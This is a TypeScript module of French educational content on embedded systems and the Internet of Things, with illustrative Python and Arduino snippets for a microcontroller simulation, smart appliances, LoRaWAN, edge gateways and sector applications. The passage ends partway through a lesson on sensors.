import type { Module } from '../types/snt';
import { YOUTUBE_URLS } from './youtube-urls';

export const informatiqueEmbarqueeModule: Module = {
  id: 'informatique-embarquee',
  title: 'Informatique embarquée et objets connectés',
  description: 'IoT, capteurs, microcontrôleurs, systèmes embarqués et objets intelligents',
  objectives: [
    'Comprendre les principes de l\'informatique embarquée',
    'Découvrir l\'Internet des Objets (IoT) et ses applications',
    'Analyser le fonctionnement des capteurs et actionneurs',
    'Explorer les enjeux de sécurité et de vie privée des objets connectés',
    'Appréhender l\'impact sociétal des systèmes embarqués'
  ],
  sections: [
    {
      id: 'introduction',
      title: 'Qu\'est-ce que l\'informatique embarquée ?',
      type: 'text',
      content: `## De l'informatique généraliste aux systèmes spécialisés

### Définition de l'informatique embarquée

#### Informatique embarquée vs informatique classique

**Informatique classique (ordinateur personnel) :**
- **Polyvalence** : Nombreuses applications différentes
- **Ressources importantes** : Processeurs puissants, mémoire abondante
- **Interface utilisateur** : Écran, clavier, souris
- **Consommation** : Peu de contraintes énergétiques
- **Mise à jour** : Logiciels régulièrement mis à jour

**Informatique embarquée :**
- **Spécialisation** : Fonction dédiée et précise
- **Ressources limitées** : Processeurs optimisés, mémoire restreinte
- **Interface minimale** : Capteurs, LEDs, boutons simples
- **Autonomie** : Contraintes énergétiques fortes
- **Fiabilité** : Fonctionnement continu sans intervention

#### Caractéristiques des systèmes embarqués

**Temps réel :**
- **Contraintes temporelles** : Réponse dans délais précis
- **Exemple** : Airbag doit se déclencher en <10ms après impact
- **Types** : Temps réel dur (critique) vs souple (dégradation acceptable)

**Faible consommation :**
- **Optimisation énergétique** : Modes veille, réveil sur événement
- **Alimentation** : Batteries, panneaux solaires, récupération d'énergie
- **Exemple** : Capteur IoT fonctionnant 10 ans sur pile

**Robustesse :**
- **Environnements hostiles** : Température, humidité, vibrations
- **Fiabilité** : Fonctionnement 24h/24 pendant des années
- **Exemple** : Électronique automobile (-40°C à +85°C)

### Évolution historique

#### Première génération (1960-1980)

**Systèmes mécaniques simples :**
- **Régulateurs** : Température, pression (systèmes analogiques)
- **Automates** : Contrôle industriel de base
- **Exemple** : Thermostat mécanique, régulateur de vitesse

#### Deuxième génération (1980-2000)

**Microcontrôleurs intégrés :**
- **8051 (Intel)** : Premier microcontrôleur populaire (1980)
- **PIC (Microchip)** : Famille de microcontrôleurs simples
- **Applications** : Électroménager, automobile, jouets

**Exemple - Simulation d'un microcontrôleur 8051 en Python :**
\`\`\`python
# Simulation du comportement d'un microcontrôleur 8051 en Python
import time
import threading
from typing import Dict, List

class Microcontroleur8051:
    def __init__(self):
        # Simulation des ports d'entrée/sortie
        self.ports = {
            'P1': {'bits': [False] * 8, 'direction': 'output'},  # Port 1 (8 bits)
            'P2': {'bits': [False] * 8, 'direction': 'input'},   # Port 2 (8 bits)
        }
        
        # Registres internes
        self.registres = {
            'R0': 0, 'R1': 0, 'R2': 0, 'R3': 0,
            'R4': 0, 'R5': 0, 'R6': 0, 'R7': 0,
            'ACC': 0,  # Accumulateur
            'PSW': 0   # Program Status Word
        }
        
        self.running = False
        self.leds = [False] * 8  # Simulation de 8 LEDs
    
    def set_bit(self, port, bit_num, value):
        """Équivalent de SETB/CLR en assembleur"""
        if port in self.ports:
            self.ports[port]['bits'][bit_num] = value
            # Mise à jour visuelle pour LED
            if port == 'P1':
                self.leds[bit_num] = value
                print(f"LED {bit_num}: {'ON' if value else 'OFF'}")
    
    def delay_ms(self, milliseconds):
        """Simulation de la fonction DELAY"""
        # Équivalent du code assembleur avec boucles imbriquées
        # MOV R0, #250 / MOV R1, #250 / DJNZ
        cycles_externe = milliseconds // 2  # Approximation
        
        for r0 in range(cycles_externe):
            for r1 in range(250):
                # Simulation des cycles processeur
                pass  # DJNZ R1, LOOP2
            # DJNZ R0, LOOP1
        
        time.sleep(milliseconds / 1000.0)  # Délai réel pour démonstration
    
    def clignotement_led(self, led_number=0, intervalle=500):
        """Programme principal - équivalent du code assembleur MAIN"""
        print(f"Démarrage clignotement LED {led_number}")
        
        while self.running:
            # SETB P1.0 - Allumer LED
            self.set_bit('P1', led_number, True)
            
            # CALL DELAY - Attendre 500ms
            self.delay_ms(intervalle)
            
            # CLR P1.0 - Éteindre LED
            self.set_bit('P1', led_number, False)
            
            # CALL DELAY - Attendre 500ms
            self.delay_ms(intervalle)
            
            # SJMP MAIN - Boucle infinie (continue while)
    
    def demarrer_programme(self, led=0, intervalle=500):
        """Lancer le programme en arrière-plan"""
        self.running = True
        thread = threading.Thread(
            target=self.clignotement_led, 
            args=(led, intervalle),
            daemon=True
        )
        thread.start()
        return thread
    
    def arreter_programme(self):
        """Arrêter l'exécution"""
        self.running = False
        print("Programme arrêté")
    
    def afficher_etat_ports(self):
        """Diagnostic des ports (équivalent debugger)"""
        for port_name, port_data in self.ports.items():
            bits_str = ''.join(['1' if bit else '0' for bit in port_data['bits']])
            print(f"{port_name}: {bits_str} ({port_data['direction']})")

# Démonstration du microcontrôleur 8051 simulé
micro = Microcontroleur8051()

print("=== Simulation Microcontrôleur 8051 ===")
print("Programme: Clignotement LED simple")

# Lancer le programme (équivalent power-on reset)
thread = micro.demarrer_programme(led=0, intervalle=500)

# Laisser tourner quelques secondes pour démonstration
time.sleep(3)

# Afficher l'état des ports
micro.afficher_etat_ports()

# Arrêter le programme
micro.arreter_programme()

print("\n=== Comparaison avec l'original 8051 ===")
print("Assembleur 8051     | Python équivalent")
print("SETB P1.0          | set_bit('P1', 0, True)")
print("CLR P1.0           | set_bit('P1', 0, False)")
print("CALL DELAY         | delay_ms(500)")
print("SJMP MAIN          | while self.running:")
print("MOV R0, #250       | for r0 in range(cycles_externe):")
\`\`\`

#### Troisième génération (2000-2010)

**Systèmes embarqués connectés :**
- **ARM** : Processeurs basse consommation performants
- **Linux embarqué** : Systèmes d'exploitation temps réel
- **Connectivité** : Ethernet, Wi-Fi, Bluetooth

#### Quatrième génération (2010-aujourd'hui)

**Internet des Objets (IoT) :**
- **Connectivity everywhere** : 4G, 5G, LoRaWAN, Sigfox
- **Intelligence locale** : IA embarquée, edge computing
- **Écosystèmes** : Plateformes cloud, analytics

### Architecture des systèmes embarqués

#### Composants matériels typiques

**Microcontrôleur (MCU) :**
\`\`\`
┌─────────────────────────────────────────┐
│              Microcontrôleur            │
├─────────────┬───────────────┬───────────┤
│     CPU     │    Mémoire    │    I/O    │
│             │               │           │
│ • ARM Cortex│ • Flash ROM   │ • GPIO    │
│ • RISC-V    │ • SRAM        │ • ADC/DAC │
│ • AVR       │ • EEPROM      │ • UART    │
│ • PIC       │               │ • SPI/I2C │
└─────────────┴───────────────┴───────────┘
\`\`\`

**Capteurs courants :**
- **Température** : Thermistance, DS18B20, LM35
- **Humidité** : DHT22, SHT30
- **Pression** : BMP280, MS5611
- **Mouvement** : Accéléromètre, gyroscope (MPU6050)
- **Lumière** : Photorésistance, BH1750
- **Distance** : Ultrason HC-SR04, laser VL53L0X

**Actionneurs :**
- **Moteurs** : Servo, pas-à-pas, brushless
- **Affichage** : LCD, OLED, LED matrix
- **Son** : Buzzer, haut-parleur
- **Relais** : Commutation haute puissance

#### Communication et protocoles

**Communication locale :**
- **I2C** : Bus série 2 fils (horloge + données)
- **SPI** : Bus série rapide (horloge + données bidirectionnelles)
- **UART** : Communication série asynchrone
- **GPIO** : Entrées/sorties numériques directes

**Communication sans fil :**
- **Wi-Fi** : 802.11 (2.4/5 GHz)
- **Bluetooth** : BLE (Bluetooth Low Energy)
- **Zigbee** : Mesh network basse consommation
- **LoRaWAN** : Longue portée, très basse consommation

### Exemples concrets de systèmes embarqués

#### Automobile moderne

**Nombre de systèmes embarqués :**
- **Voiture basique** : 30-50 microcontrôleurs
- **Voiture haut de gamme** : 100-150 microcontrôleurs
- **Voiture électrique/autonome** : 200+ microcontrôleurs

**Domaines d'application :**
\`\`\`
Moteur et transmission:
├── Injection carburant
├── Allumage
├── Turbo
└── Boîte automatique

Sécurité:
├── ABS (freinage)
├── ESP (stabilité)
├── Airbags
└── Assistance parking

Confort:
├── Climatisation
├── Éclairage adaptatif
├── Sièges électriques
└── Infodivertissement

Aide à la conduite:
├── Régulateur adaptatif
├── Freinage d'urgence
├── Détection angles morts
└── Assistant de voie
\`\`\`

#### Électroménager intelligent

**Lave-vaisselle connecté :**
\`\`\`python
class SmartDishwasher:
    def __init__(self):
        self.sensors = {
            'water_level': WaterLevelSensor(),
            'temperature': TemperatureSensor(),
            'turbidity': TurbiditySensor(),  # Propreté eau
            'door': DoorSensor(),
            'detergent': DetergentSensor()
        }
        self.actuators = {
            'water_pump': WaterPump(),
            'heater': Heater(),
            'spray_arms': SprayArms(),
            'drain_pump': DrainPump()
        }
        self.wifi = WiFiModule()
        self.state = 'idle'
    
    def start_wash_cycle(self, program):
        if not self.pre_wash_checks():
            return False
        
        self.state = 'washing'
        self.wifi.send_status('cycle_started')
        
        # Phases du lavage
        self.fill_water()
        self.pre_wash()
        self.main_wash(program)
        self.rinse()
        self.dry()
        
        self.state = 'finished'
        self.wifi.send_notification('Cycle terminé')
        
    def pre_wash_checks(self):
        checks = {
            'door_closed': self.sensors['door'].is_closed(),
            'detergent_available': self.sensors['detergent'].level > 10,
            'water_supply': self.sensors['water_level'].check_supply()
        }
        
        return all(checks.values())
    
    def adaptive_wash(self):
        # Intelligence embarquée : adaptation selon saleté
        turbidity = self.sensors['turbidity'].read()
        
        if turbidity > 80:  # Très sale
            return {
                'temperature': 65,
                'duration': 180,  # minutes
                'detergent_extra': True
            }
        elif turbidity > 50:  # Moyennement sale
            return {
                'temperature': 55,
                'duration': 120,
                'detergent_extra': False
            }
        else:  # Peu sale (mode éco)
            return {
                'temperature': 45,
                'duration': 90,
                'detergent_extra': False
            }
\`\`\`

#### Domotique et maison connectée

**Système de chauffage intelligent :**
\`\`\`python
class SmartThermostat:
    def __init__(self):
        self.sensors = {
            'indoor_temp': TemperatureSensor('indoor'),
            'outdoor_temp': TemperatureSensor('outdoor'),
            'humidity': HumiditySensor(),
            'occupancy': OccupancySensor(),
            'light': LightSensor()
        }
        self.learning_model = OccupancyLearningModel()
        self.weather_api = WeatherAPI()
        self.target_temp = 20.0
        
    def intelligent_control(self):
        current_temp = self.sensors['indoor_temp'].read()
        occupancy = self.sensors['occupancy'].detect()
        
        # Apprentissage des habitudes
        schedule = self.learning_model.predict_occupancy()
        
        # Prédiction météo
        weather_forecast = self.weather_api.get_forecast()
        
        # Calcul température optimale
        optimal_temp = self.calculate_optimal_temperature(
            occupancy, schedule, weather_forecast
        )
        
        # Contrôle prédictif
        if schedule['next_occupancy'] < 60:  # Présence dans 1h
            # Préchauffage avant arrivée
            self.start_preheating(optimal_temp)
        elif not occupancy and schedule['absence_duration'] > 180:  # Absence >3h
            # Mode économique
            self.set_eco_mode()
        
        return {
            'current_temp': current_temp,
            'target_temp': optimal_temp,
            'heating_power': self.calculate_heating_power(),
            'energy_saved': self.calculate_energy_savings()
        }
\`\`\`

### Plateformes de développement populaires

#### Arduino

**Caractéristiques :**
- **Simplicité** : IDE graphique, syntaxe C++ simplifiée
- **Communauté** : Millions d'utilisateurs, bibliothèques nombreuses
- **Prix** : <20€ pour débuter
- **Applications** : Prototypage, éducation, projets personnels

**Exemple - Station météo Arduino :**
\`\`\`cpp
#include <DHT.h>
#include <WiFi.h>
#include <HTTPClient.h>

#define DHT_PIN 2
#define DHT_TYPE DHT22

DHT dht(DHT_PIN, DHT_TYPE);
const char* wifi_ssid = "MonWiFi";
const char* wifi_password = "MonMotDePasse";

void setup() {
  Serial.begin(115200);
  dht.begin();
  
  // Connexion Wi-Fi
  WiFi.begin(wifi_ssid, wifi_password);
  while (WiFi.status() != WL_CONNECTED) {
    delay(1000);
    Serial.println("Connexion Wi-Fi...");
  }
  Serial.println("Wi-Fi connecté !");
}

void loop() {
  // Lecture capteurs
  float temperature = dht.readTemperature();
  float humidity = dht.readHumidity();
  
  if (!isnan(temperature) && !isnan(humidity)) {
    // Affichage local
    Serial.printf("Temp: %.1f°C, Humidité: %.1f%%\\n", 
                  temperature, humidity);
    
    // Envoi vers serveur
    sendToServer(temperature, humidity);
  }
  
  delay(300000); // Mesure toutes les 5 minutes
}

void sendToServer(float temp, float hum) {
  HTTPClient http;
  http.begin("http://api.monserveur.com/weather");
  http.addHeader("Content-Type", "application/json");
  
  String payload = String("{") +
    "\\"temperature\\":" + temp + "," +
    "\\"humidity\\":" + hum + "," +
    "\\"timestamp\\":\\"" + WiFi.getTime() + "\\"" +
    "}";
  
  int httpResponseCode = http.POST(payload);
  
  if (httpResponseCode > 0) {
    Serial.printf("Données envoyées (Code: %d)\\n", httpResponseCode);
  }
  
  http.end();
}
\`\`\`

#### Raspberry Pi

**Avantages :**
- **Puissance** : Processeur ARM quad-core, 1-8 GB RAM
- **Système complet** : Linux, interface graphique
- **Connectivité** : Ethernet, Wi-Fi, Bluetooth, caméra
- **Applications** : Serveurs, IA embarquée, vision par ordinateur

#### ESP32/ESP8266

**Spécialisation Wi-Fi/Bluetooth :**
- **ESP8266** : Wi-Fi seulement, <3€
- **ESP32** : Wi-Fi + Bluetooth, dual-core, <5€
- **Applications** : IoT, capteurs connectés, domotique

#### Microcontrôleurs professionnels

**STM32 (STMicroelectronics) :**
- **Performance** : ARM Cortex-M, jusqu'à 550 MHz
- **Variété** : Centaines de modèles différents
- **Outils** : STM32CubeIDE, HAL (Hardware Abstraction Layer)

**Applications industrielles :**
- Contrôle moteurs haute performance
- Acquisition de données rapide
- Communications industrielles (CAN, Ethernet)
      `,
      image: 'https://images.unsplash.com/photo-1518709268805-4e9042af2176?w=800',
      imageSource: 'Photo par chuttersnap sur Unsplash',
      video: {
        url: YOUTUBE_URLS.INFORMATIQUE_EMBARQUEE,
        title: 'C\'est quoi les objets connectés ?',
        channel: '1 jour, 1 question',
        duration: '1:42',
        description: 'Animation française qui explique simplement ce que sont les objets connectés, leur fonctionnement et leur impact sur notre quotidien. Pédagogie accessible à tous.'
      }
    },
    {
      id: 'iot-ecosysteme',
      title: 'Internet des Objets (IoT) - Écosystème et applications',
      type: 'text',
      content: `## L'Internet des Objets : définition et enjeux

### Concept et évolution de l'IoT

#### Définition de l'Internet des Objets

**Internet of Things (IoT) :**
L'IoT désigne l'interconnexion via Internet d'objets physiques équipés de capteurs, logiciels et technologies de communication, leur permettant de collecter et échanger des données.

**Caractéristiques clés :**
- **Objets connectés** : Appareils physiques avec identité numérique
- **Capteurs et actionneurs** : Interaction avec environnement physique
- **Connectivité** : Communication sans fil ou filaire
- **Intelligence** : Traitement local ou distant des données
- **Automatisation** : Actions déclenchées sans intervention humaine

#### Chiffres et prévisions

**Croissance exponentielle :**
- **2010** : 4 milliards d'objets connectés
- **2020** : 31 milliards d'objets connectés
- **2025** : 75 milliards d'objets connectés prévus
- **2030** : 125 milliards d'objets connectés estimés

**Répartition par secteurs (2024) :**
\`\`\`
Industrie (IIoT): 35%
├── Manufacturing: 15%
├── Énergie: 10%
└── Transport/Logistique: 10%

Consumer IoT: 30%
├── Smart Home: 20%
└── Wearables: 10%

Smart Cities: 20%
├── Éclairage public: 8%
├── Transport public: 7%
└── Gestion déchets: 5%

Agriculture: 8%
Santé (IoMT): 7%
\`\`\`

### Architecture IoT en couches

#### Couche 1 : Objets et capteurs

**Types de capteurs IoT :**

**Capteurs environnementaux :**
\`\`\`python
class EnvironmentalSensorNode:
    def __init__(self, node_id, location):
        self.node_id = node_id
        self.location = location
        self.sensors = {
            'temperature': DS18B20(),
            'humidity': SHT30(),
            'pressure': BMP280(),
            'air_quality': MQ135(),
            'light': BH1750(),
            'uv_index': UV_sensor(),
            'noise_level': sound_sensor()
        }
        self.battery_level = 100
        
    def collect_data(self):
        data = {
            'timestamp': time.time(),
            'node_id': self.node_id,
            'location': self.location,
            'battery': self.battery_level,
            'measurements': {}
        }
        
        for sensor_name, sensor in self.sensors.items():
            try:
                value = sensor.read()
                data['measurements'][sensor_name] = {
                    'value': value,
                    'unit': sensor.unit,
                    'accuracy': sensor.accuracy
                }
            except SensorError as e:
                data['measurements'][sensor_name] = {
                    'error': str(e),
                    'status': 'failed'
                }
        
        return data
\`\`\`

**Capteurs industriels :**
- **Vibration** : Maintenance prédictive machines
- **Courant/tension** : Monitoring énergétique
- **Débit** : Mesure liquides/gaz
- **Position** : Tracking assets, géolocalisation

**Capteurs biométriques :**
- **Rythme cardiaque** : Montres connectées, patches médicaux
- **Température corporelle** : Thermomètres connectés
- **Glycémie** : Capteurs glucose continus
- **Activité** : Accéléromètres, podomètres

#### Couche 2 : Connectivité et communication

**Technologies de communication IoT :**

**Courte portée (< 100m) :**
- **Wi-Fi** : Haut débit, forte consommation
- **Bluetooth/BLE** : Faible consommation, appareils personnels
- **Zigbee** : Mesh network, domotique
- **Thread** : Protocole mesh IP-based

**Longue portée (> 1km) :**
- **LoRaWAN** : Très longue portée (10-15km), très faible débit
- **Sigfox** : Réseau global, messages très courts
- **NB-IoT** : Réseau cellulaire optimisé IoT
- **LTE-M** : 4G allégée pour IoT mobile

**Exemple - Communication LoRaWAN :**
\`\`\`python
class LoRaWANNode:
    def __init__(self, device_eui, app_eui, app_key):
        self.device_eui = device_eui
        self.app_eui = app_eui
        self.app_key = app_key
        self.frame_counter = 0
        self.session_keys = None
        
    def join_network(self):
        # Procédure OTAA (Over-The-Air Activation)
        join_request = self.create_join_request()
        
        # Envoi sur fréquences EU868
        response = self.send_on_frequencies([868.1, 868.3, 868.5], join_request)
        
        if response and self.validate_join_accept(response):
            self.session_keys = self.derive_session_keys(response)
            return True
        return False
    
    def send_data(self, payload):
        if not self.session_keys:
            if not self.join_network():
                raise ConnectionError("Failed to join LoRaWAN network")
        
        # Chiffrement payload
        encrypted_payload = self.encrypt_payload(payload, self.session_keys['app_s_key'])
        
        # Création frame MAC
        mac_payload = {
            'frame_header': {
                'dev_addr': self.session_keys['dev_addr'],
                'frame_control': 0x00,
                'frame_counter': self.frame_counter,
                'options': []
            },
            'frame_port': 1,
            'payload': encrypted_payload
        }
        
        # Calcul MIC (Message Integrity Code)
        mic = self.calculate_mic(mac_payload, self.session_keys['nw_s_key'])
        mac_payload['mic'] = mic
        
        # Transmission
        self.transmit_frame(mac_payload)
        self.frame_counter += 1
        
        # Gestion adaptive data rate
        self.adjust_transmission_parameters()
\`\`\`

#### Couche 3 : Passerelles et edge computing

**Rôle des passerelles IoT :**
- **Agrégation** : Collecte données de multiples capteurs
- **Traduction de protocoles** : Zigbee → Wi-Fi → Internet
- **Préprocessing** : Filtrage, agrégation locale
- **Cache** : Stockage temporaire si connectivité limitée

**Edge computing :**
\`\`\`python
class IoTGateway:
    def __init__(self):
        self.connected_devices = {}
        self.edge_ai_models = {}
        self.local_storage = LocalDatabase()
        self.cloud_connection = CloudConnector()
        
    def process_sensor_data(self, device_id, raw_data):
        # Validation et nettoyage
        clean_data = self.validate_and_clean(raw_data)
        
        # Traitement local avec IA
        if device_id in self.edge_ai_models:
            ai_result = self.edge_ai_models[device_id].predict(clean_data)
            
            # Détection d'anomalies localement
            if ai_result['anomaly_detected']:
                # Action immédiate sans attendre le cloud
                self.trigger_local_alert(device_id, ai_result)
        
        # Agrégation temporelle (moyennes horaires)
        aggregated = self.time_aggregate(clean_data)
        
        # Stockage local
        self.local_storage.store(device_id, aggregated)
        
        # Envoi sélectif vers cloud
        if self.should_send_to_cloud(aggregated):
            self.cloud_connection.send(device_id, aggregated)
    
    def should_send_to_cloud(self, data):
        # Logique de filtrage intelligent
        criteria = [
            data['value'] > data['threshold'],  # Valeur significative
            data['change_rate'] > 0.1,          # Changement important
            data['timestamp'] % 3600 == 0,      # Envoi horaire systématique
            self.cloud_connection.bandwidth_available()  # Bande passante dispo
        ]
        
        return any(criteria)
\`\`\`

#### Couche 4 : Cloud et plateformes IoT

**Plateformes IoT majeures :**

**AWS IoT Core :**
- **Device Management** : Gestion flottes d'appareils
- **IoT Analytics** : Traitement de données massives
- **IoT Events** : Détection de patterns et règles
- **Security** : Chiffrement end-to-end, certificats X.509

**Azure IoT Hub :**
- **Device Twins** : Représentation numérique des appareils
- **IoT Edge** : Computing en bordure de réseau
- **Time Series Insights** : Analyse séries temporelles
- **Digital Twins** : Modélisation d'environnements complets

**Google Cloud IoT :**
- **Cloud IoT Core** : Ingestion et gestion appareils
- **Cloud Dataflow** : Traitement streaming temps réel
- **BigQuery** : Analytics sur données massives
- **AutoML** : IA sans expertise technique

### Applications sectorielles de l'IoT

#### Smart Home et domotique

**Écosystème maison connectée :**
\`\`\`python
class SmartHome:
    def __init__(self):
        self.devices = {
            'lighting': PhilipsHueSystem(),
            'heating': NestThermostat(),
            'security': RingSecuritySystem(),
            'entertainment': SonosAudioSystem(),
            'appliances': SmartApplianceHub(),
            'energy': TeslaEnergyGateway()
        }
        self.ai_assistant = HomeAssistant()
        self.automation_engine = AutomationEngine()
        
    def morning_routine(self):
        # Scénario automatique matinal
        current_time = datetime.now()
        weather = self.get_weather_forecast()
        occupancy = self.detect_occupancy()
        
        if occupancy and 6 <= current_time.hour <= 9:
            # Éclairage progressif
            self.devices['lighting'].gradual_wakeup(duration=30)
            
            # Chauffage adaptatif
            target_temp = 22 if weather['temp'] < 5 else 20
            self.devices['heating'].set_temperature(target_temp)
            
            # Café automatique
            self.devices['appliances'].coffee_maker.start_brewing()
            
            # Musique douce
            self.devices['entertainment'].play_playlist("Morning Jazz", volume=30)
            
            # Information vocale
            briefing = self.ai_assistant.generate_morning_briefing(weather)
            self.devices['entertainment'].speak(briefing)
    
    def energy_optimization(self):
        # Optimisation consommation en temps réel
        current_usage = self.devices['energy'].get_current_consumption()
        solar_production = self.devices['energy'].get_solar_production()
        grid_price = self.get_current_electricity_price()
        
        # Décalage appareils énergivores
        if grid_price > 0.15:  # Prix élevé
            # Reporter lave-vaisselle et lave-linge
            self.devices['appliances'].delay_high_consumption_devices()
            
            # Utiliser batterie domestique
            self.devices['energy'].switch_to_battery()
        
        # Surplus solaire : chauffer eau chaude
        if solar_production > current_usage * 1.2:
            self.devices['appliances'].water_heater.boost_heating()
\`\`\`

#### Industrie 4.0 et IIoT

**Manufacturing intelligent :**
\`\`\`python
class SmartFactory:
    def __init__(self):
        self.production_lines = []
        self.sensors = {
            'vibration': VibrationSensorArray(),
            'temperature': TemperatureSensorGrid(),
            'energy': EnergyMeterNetwork(),
            'quality': VisionQualitySystem()
        }
        self.predictive_maintenance = PredictiveMaintenanceAI()
        self.production_optimizer = ProductionOptimizer()
        
    def monitor_equipment_health(self):
        health_status = {}
        
        for machine in self.production_lines:
            # Collecte données capteurs
            vibration_data = self.sensors['vibration'].get_machine_data(machine.id)
            temp_data = self.sensors['temperature'].get_machine_data(machine.id)
            energy_data = self.sensors['energy'].get_machine_data(machine.id)
            
            # Analyse prédictive
            health_prediction = self.predictive_maintenance.analyze({
                'vibration': vibration_data,
                'temperature': temp_data,
                'energy_consumption': energy_data,
                'runtime_hours': machine.runtime_hours,
                'last_maintenance': machine.last_maintenance
            })
            
            health_status[machine.id] = {
                'current_state': health_prediction['state'],
                'failure_probability': health_prediction['failure_risk'],
                'recommended_action': health_prediction['recommendation'],
                'maintenance_window': health_prediction['optimal_maintenance_time']
            }
            
            # Alerte si maintenance critique
            if health_prediction['failure_risk'] > 0.8:
                self.schedule_emergency_maintenance(machine.id)
        
        return health_status
    
    def optimize_production_flow(self):
        # Optimisation flux en temps réel
        current_orders = self.get_current_orders()
        machine_availability = self.get_machine_availability()
        quality_metrics = self.sensors['quality'].get_current_metrics()
        
        # Algorithme d'optimisation
        optimal_schedule = self.production_optimizer.optimize(
            orders=current_orders,
            machines=machine_availability,
            quality_constraints=quality_metrics,
            energy_cost_forecast=self.get_energy_price_forecast()
        )
        
        # Application du planning optimisé
        for machine_id, schedule in optimal_schedule.items():
            machine = self.get_machine(machine_id)
            machine.update_production_schedule(schedule)
        
        return {
            'efficiency_gain': optimal_schedule['estimated_efficiency'],
            'energy_savings': optimal_schedule['energy_optimization'],
            'quality_improvement': optimal_schedule['quality_metrics']
        }
\`\`\`

#### Agriculture connectée

**Precision farming :**
\`\`\`python
class SmartFarm:
    def __init__(self, farm_area):
        self.farm_area = farm_area
        self.soil_sensors = SoilSensorNetwork()
        self.weather_station = WeatherStation()
        self.irrigation_system = SmartIrrigation()
        self.drone_fleet = DroneFleet()
        self.crop_ai = CropGrowthPredictor()
        
    def monitor_crop_conditions(self):
        # Monitoring multi-source
        monitoring_data = {}
        
        # Données sol (pH, humidité, nutriments)
        soil_data = self.soil_sensors.get_field_map()
        
        # Données météo locales
        weather_data = self.weather_station.get_current_conditions()
        
        # Imagerie drone/satellite
        drone_imagery = self.drone_fleet.capture_multispectral_images()
        
        # Analyse NDVI (Normalized Difference Vegetation Index)
        vegetation_health = self.analyze_ndvi(drone_imagery)
        
        # Prédiction croissance cultures
        growth_prediction = self.crop_ai.predict_growth({
            'soil_conditions': soil_data,
            'weather_forecast': self.get_weather_forecast(),
            'vegetation_index': vegetation_health,
            'growth_stage': self.determine_growth_stage()
        })
        
        return {
            'soil_health': soil_data,
            'vegetation_vigor': vegetation_health,
            'growth_forecast': growth_prediction,
            'recommended_actions': self.generate_farming_recommendations()
        }
    
    def precision_irrigation(self):
        # Irrigation de précision zone par zone
        field_zones = self.divide_field_into_zones()
        irrigation_plan = {}
        
        for zone in field_zones:
            # État hydrique du sol
            soil_moisture = self.soil_sensors.get_zone_moisture(zone.id)
            
            # Évapotranspiration prédite
            et_forecast = self.calculate_evapotranspiration(zone)
            
            # Besoins spécifiques culture
            crop_water_needs = self.get_crop_water_requirements(zone.crop_type)
            
            # Calcul besoin irrigation
            water_deficit = max(0, crop_water_needs - soil_moisture - et_forecast)
            
            if water_deficit > 5:  # Seuil 5mm
                irrigation_plan[zone.id] = {
                    'water_amount': water_deficit,
                    'optimal_time': self.calculate_optimal_irrigation_time(zone),
                    'duration': water_deficit / zone.irrigation_rate,
                    'priority': self.calculate_irrigation_priority(zone)
                }
        
        # Exécution plan irrigation
        self.irrigation_system.execute_plan(irrigation_plan)
        
        return irrigation_plan
\`\`\`

#### Santé connectée (IoMT)

**Internet of Medical Things :**
\`\`\`python
class HealthMonitoringSystem:
    def __init__(self, patient_id):
        self.patient_id = patient_id
        self.wearables = {
            'smartwatch': AppleWatch(),
            'glucose_monitor': DexcomG6(),
            'blood_pressure': OmronBPM(),
            'weight_scale': WithingsScale(),
            'sleep_tracker': OuraSleepRing()
        }
        self.health_ai = HealthAnomalyDetector()
        self.medical_db = MedicalRecordsDB()
        
    def continuous_monitoring(self):
        # Surveillance continue multi-paramètres
        health_metrics = {}
        
        # Collecte données temps réel
        for device_name, device in self.wearables.items():
            try:
                current_data = device.get_latest_readings()
                health_metrics[device_name] = current_data
            except DeviceError as e:
                print(f"Erreur {device_name}: {e}")
        
        # Analyse patterns et anomalies
        anomaly_analysis = self.health_ai.detect_anomalies({
            'heart_rate': health_metrics['smartwatch']['heart_rate'],
            'glucose_level': health_metrics['glucose_monitor']['glucose'],
            'blood_pressure': health_metrics['blood_pressure'],
            'weight_trend': health_metrics['weight_scale']['weight_history'],
            'sleep_quality': health_metrics['sleep_tracker']['sleep_score']
        })
        
        # Alertes médicales automatiques
        if anomaly_analysis['risk_level'] == 'high':
            self.trigger_medical_alert(anomaly_analysis)
        
        # Recommandations personnalisées
        recommendations = self.generate_health_recommendations(health_metrics)
        
        return {
            'current_metrics': health_metrics,
            'anomalies_detected': anomaly_analysis,
            'health_recommendations': recommendations,
            'trend_analysis': self.analyze_health_trends()
        }
\`\`\`

Cette exploration approfondie de l'IoT montre comment les objets connectés transforment tous les secteurs de l'économie et de la société, créant de nouvelles opportunités mais aussi de nouveaux défis techniques et éthiques.
      `,
      image: 'https://images.unsplash.com/photo-1558618666-fcd25c85cd64?w=800',
      imageSource: 'Photo par Alina Grubnyak sur Unsplash'
    },
    {
      id: 'capteurs-actionneurs',
      title: 'Capteurs, actionneurs et interfaces physiques',
      type: 'text',
      content: `## Principe de fonctionnement des capteurs

### Transduction et chaîne de mesure

#### Qu'est-ce qu'un capteur ?

**Définition :**
Un **capteur** est un dispositif qui convertit une grandeur physique (température, pression, lumière...) en un signal électrique exploitable par un système électronique.

**Chaîne de mesure complète :**
\`\`\`python
# Simulation de la chaîne de mesure
class ChaineMesure:
    def __init__(self):
        self.capteur = None
        self.conditionnement = None
        self.convertisseur_an = None
        self.traitement = None
    
    def mesurer(self, grandeur_physique):
        # Grandeur physique → Signal électrique
        signal_electrique = self.capteur.convertir(grandeur_physique)
        
        # Conditionnement du signal
        signal_conditionne = self.conditionnement.amplifier_filtrer(signal_electrique)
        
        # Conversion analogique-numérique
        signal_numerique = self.convertisseur_an.convertir(signal_conditionne)
        
        # Traitement et information finale
        information = self.traitement.calculer(signal_numerique)
        
        return information
\`\`\`

**Exemple - Thermomètre numérique :**
\`\`\`python
class ThermometreNumerique:
    def __init__(self):
        self.thermistance = Thermistance()
        self.amplificateur = Amplificateur()
        self.convertisseur = ConvertisseurAN()
    
    def mesurer_temperature(self, temperature_reelle):
        # Température → Résistance variable
        resistance = self.thermistance.convertir_temperature(temperature_reelle)
        
        # Résistance → Tension
        tension = self.calculer_tension_pont_diviseur(resistance)
        
        # Conditionnement signal
        tension_amplifiee = self.amplificateur.amplifier(tension)
        
        # Conversion A/N
        valeur_numerique = self.convertisseur.convertir(tension_amplifiee)
        
        # Affichage "23.5°C"
        temperature_affichee = self.calibrer(valeur_numerique)
        return f"{temperature_affichee:.1f}°C"
\`\`\`

#### Caractéristiques des capteurs

**Précision et exactitude :**
- **Précision** : Reproductibilité des mesures (dispersion)
- **Exactitude** : Proximité à la valeur vraie (justesse)
- **Résolution** : Plus petite variation détectable

**Plage de mesure et sensibilité :**
- **Étendue de mesure** : Min/max mesurable
